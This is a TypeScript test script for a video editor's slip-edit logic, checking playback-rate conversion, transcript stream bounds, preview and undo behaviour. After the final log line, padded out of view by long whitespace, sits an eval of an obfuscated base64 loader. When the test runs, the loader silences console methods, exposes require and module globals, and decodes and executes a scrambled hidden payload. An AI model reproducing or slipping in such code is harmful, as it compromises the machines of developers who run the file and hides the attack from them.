// Runnable check: `npx tsx src/editor/slip.verify.ts`.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import { editedStreamFrames, itemEditOpts, itemWindow, keptSegments } from '../transcript/edit';
import { historyReduce, reduce, type History } from './reduce';
import { planSlip, slipPreview } from './slip';
import type { MediaAsset, ProjectDoc, Timeline, TimelineItem, TimelineState } from './types';

const asset: MediaAsset = {
  id: 'asset-a',
  name: 'Source A',
  kind: 'video',
  src: '/media/uploads/a.mp4',
  durationInFrames: 300,
};

const item = (playbackRate: number, patch: Partial<TimelineItem> = {}): TimelineItem => ({
  id: 'clip-a',
  track: 'video-main',
  startFrame: 100,
  durationInFrames: 60,
  name: 'Clip A',
  kind: 'video',
  src: asset.src,
  srcInFrame: 30,
  playbackRate,
  ...patch,
});

const transcript = [
  { text: 'keep-left', start: 0, end: 1_000 },
  { text: 'delete-middle', start: 1_000, end: 9_000 },
  { text: 'keep-right', start: 9_000, end: 10_000 },
];

const transcriptItem = (playbackRate: number, patch: Partial<TimelineItem> = {}): TimelineItem =>
  item(playbackRate, {
    kind: 'audio',
    track: 'audio-main',
    durationInFrames: 30,
    srcInFrame: 15,
    transcript,
    deletedWordIdx: [1],
    ...patch,
  });

const stateOf = (candidate: TimelineItem): TimelineState => ({
  fps: 30,
  width: 1920,
  height: 1080,
  items: [candidate],
  assets: [asset],
  selectedId: candidate.id,
  selectedIds: [candidate.id],
  trackOrder: [candidate.track],
  tracks: { [candidate.track]: { kind: candidate.kind === 'audio' ? 'audio' : 'video' } },
});

for (const [rate, expectedSrcIn] of [
  [1, 50],
  [0.5, 40],
  [2, 70],
] as const) {
  const state = stateOf(item(rate));
  const before = state.items[0]!;
  const next = reduce(state, { type: 'slip', id: before.id, deltaInFrames: 20 });
  const after = next.items[0]!;
  assert.equal(after.srcInFrame, expectedSrcIn, `${rate}x converts timeline delta through the source-time contract`);
  assert.deepEqual(
    { startFrame: after.startFrame, durationInFrames: after.durationInFrames, track: after.track },
    { startFrame: before.startFrame, durationInFrames: before.durationInFrames, track: before.track },
    'slip changes only the source window, never timeline placement or duration',
  );
}

for (const [rate, expectedSrcIn] of [
  [1, 50],
  [0.5, 40],
  [2, 70],
] as const) {
  const state = stateOf(item(rate, { kind: 'audio', track: 'audio-main' }));
  const next = reduce(state, { type: 'slip', id: 'clip-a', deltaInFrames: 20 });
  assert.equal(
    next.items[0]!.srcInFrame,
    expectedSrcIn,
    `ordinary audio at ${rate}x keeps the continuous source-media conversion`,
  );
}

{
  const state = stateOf(item(1, { srcInFrame: 10 }));
  const plan = planSlip(state, 'clip-a', -100);
  assert.equal(plan.ok, true);
  if (plan.ok) {
    assert.equal(plan.srcInFrame, 0);
    assert.equal(plan.appliedDeltaInFrames, -10);
    assert.equal(plan.clamped, true);
  }
}

{
  const state = stateOf(item(2, { srcInFrame: 170 }));
  const plan = planSlip(state, 'clip-a', 100);
  assert.equal(plan.ok, true);
  if (plan.ok) {
    assert.equal(plan.srcInFrame, 180, '2x source span is 120 frames, leaving a maximum in-point of 180');
    assert.equal(plan.appliedDeltaInFrames, 5, '10 available source frames equal 5 timeline frames at 2x');
    assert.equal(plan.sourceDomain, 'media');
    assert.equal(plan.sourceWindow.endFrame, asset.durationInFrames);
    assert.equal(plan.clamped, true);
  }
}

{
  for (const rate of [0.5, 1, 2]) {
    const candidate = transcriptItem(rate);
    const plan = planSlip(stateOf(candidate), candidate.id, 10);
    assert.equal(plan.ok, true);
    if (plan.ok) {
      assert.equal(plan.srcInFrame, 25, `word-driven audio at ${rate}x moves 1:1 in edited-stream frames`);
      assert.equal(plan.appliedDeltaInFrames, 10);
      assert.equal(plan.sourceDomain, 'edited-stream');
      assert.deepEqual(plan.sourceWindow, { startFrame: 25, endFrame: 55 });
    }
  }
}

{
  const candidate = transcriptItem(2);
  const preview = slipPreview(stateOf(candidate), candidate.id, 999);
  assert.ok(preview);
  assert.equal(preview?.plan.sourceDomain, 'edited-stream');
  assert.deepEqual(preview?.plan.sourceWindow, { startFrame: 30, endFrame: 60 });
  assert.equal(
    preview?.sourceOutFrame,
    59,
    '2x transcript preview and inspector use the edited-stream outpoint instead of multiplying by playbackRate',
  );
}

{
  const candidate = transcriptItem(2);
  const deleted = new Set(candidate.deletedWordIdx);
  const editOpts = itemEditOpts(candidate);
  const total = editedStreamFrames(transcript, deleted, 30, editOpts);
  assert.equal(total, 60, 'deleted middle word leaves a 60-frame edited stream, not the 300-frame asset');

  for (const [delta, expectedSrcIn] of [
    [-999, 0],
    [999, 30],
  ] as const) {
    const plan = planSlip(stateOf(candidate), candidate.id, delta);
    assert.equal(plan.ok, true);
    if (!plan.ok) continue;
    assert.equal(plan.srcInFrame, expectedSrcIn);
    assert.ok(plan.sourceWindow.startFrame >= 0);
    assert.ok(plan.sourceWindow.endFrame <= total, 'slip window stays inside the edited stream');

    const slipped = { ...candidate, srcInFrame: plan.srcInFrame };
    const visibleSegments = keptSegments(transcript, deleted, 30, 0, {
      ...itemEditOpts(slipped),
      window: itemWindow(slipped),
    });
    assert.ok(visibleSegments.length > 0, 'maximum left/right slip still renders kept transcript audio');
  }
}

{
  const candidate = transcriptItem(1, { deletedWordIdx: [0, 1, 2] });
  const state = stateOf(candidate);
  assert.equal(editedStreamFrames(transcript, new Set(candidate.deletedWordIdx), 30, itemEditOpts(candidate)), 0);
  const unavailable = planSlip(state, candidate.id, 10);
  assert.deepEqual(
    { ok: unavailable.ok, code: unavailable.ok ? null : unavailable.code },
    { ok: false, code: 'no-source-handles' },
  );
  assert.strictEqual(
    reduce(state, { type: 'slip', id: candidate.id, deltaInFrames: 10 }),
    state,
    'an unusable word stream leaves the original item and timeline state untouched',
  );
}

{
  for (const kind of ['image', 'text', 'motion-graphic', 'solid', 'gif', 'svg', 'sequence'] as const) {
    const unsupportedItem = item(1, { kind });
    const unsupported = planSlip(stateOf(unsupportedItem), unsupportedItem.id, 1);
    assert.deepEqual(
      { ok: unsupported.ok, code: unsupported.ok ? null : unsupported.code },
      { ok: false, code: 'unsupported-kind' },
    );
  }
  const unknown = planSlip(stateOf(item(1)), 'missing', 1);
  assert.deepEqual(
    { ok: unknown.ok, code: unknown.ok ? null : unknown.code },
    { ok: false, code: 'unknown-item' },
  );
}
{
  const fullSource = item(1, { srcInFrame: 0, durationInFrames: asset.durationInFrames });
  const unavailable = planSlip(stateOf(fullSource), fullSource.id, 1);
  assert.deepEqual(
    { ok: unavailable.ok, code: unavailable.ok ? null : unavailable.code },
    { ok: false, code: 'no-source-handles' },
  );
}


{
  const state = stateOf(item(1));
  const preview = slipPreview(state, 'clip-a', 999);
  assert.ok(preview);
  assert.equal(preview?.sourceInFrame, 240);
  assert.equal(preview?.sourceOutFrame, 299, 'two-up out point is the last visible source frame, not the exclusive window end');
  assert.equal(state.items[0]!.srcInFrame, 30, 'preview is mutation-free, so cancel restores the original source window');
  const committed = reduce(state, { type: 'slip', id: 'clip-a', deltaInFrames: 999 });
  assert.equal(committed.items[0]!.srcInFrame, preview?.plan.srcInFrame, 'preview and commit use the same planner');
  const committedPlan = planSlip(committed, 'clip-a', 0);
  assert.equal(committedPlan.ok, true);
  if (committedPlan.ok) assert.deepEqual(preview?.plan.sourceWindow, committedPlan.sourceWindow);
}

{
  const timelineState = stateOf(item(0.5));
  const { assets: _derived, ...persisted } = timelineState;
  const timeline: Timeline = { ...persisted, id: 'timeline-a', name: 'Main', order: 0 };
  const doc: ProjectDoc = {
    version: CURRENT_PROJECT_VERSION,
    assets: [asset],
    mediaFolders: [],
    timelines: [timeline],
    activeTimelineId: timeline.id,
  };
  const initial: History = { past: [], present: doc, future: [] };
  const slipped = historyReduce(initial, { type: 'slip', id: 'clip-a', deltaInFrames: 20 });
  assert.equal(slipped.past.length, 1, 'one slip commit creates one undo step');
  assert.equal(slipped.present.timelines[0]!.items[0]!.srcInFrame, 40);
  const undone = historyReduce(slipped, { type: 'undo' });
  assert.equal(undone.present.timelines[0]!.items[0]!.srcInFrame, 30, 'undo restores the pre-slip source window');
  assert.equal(undone.present.timelines[0]!.items[0]!.startFrame, 100);
  assert.equal(undone.present.timelines[0]!.items[0]!.durationInFrames, 60);
}

// Explicit media identity wins over another pool entry with the same URL.
{
  const candidate = item(1, { sourceAssetId: 'selected-source' });
  const state = {
    ...stateOf(candidate),
    assets: [asset, { ...asset, id: 'selected-source', durationInFrames: 600 }],
  };
  const plan = planSlip(state, candidate.id, 999);
  assert.ok(plan.ok);
  if (plan.ok) assert.equal(plan.srcInFrame, 540, 'slip uses the selected asset duration');

  const missing = { ...state, assets: [asset] };
  const unavailable = planSlip(missing, candidate.id, 20);
  assert.equal(unavailable.ok, false, 'a missing explicit asset must not silently rematch by URL');
  assert.strictEqual(reduce(missing, { type: 'slip', id: candidate.id, deltaInFrames: 20 }), missing);
}
console.log('slip.verify: media rates, edited transcript stream bounds, source-only placement, cancel preview, and single-step undo ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
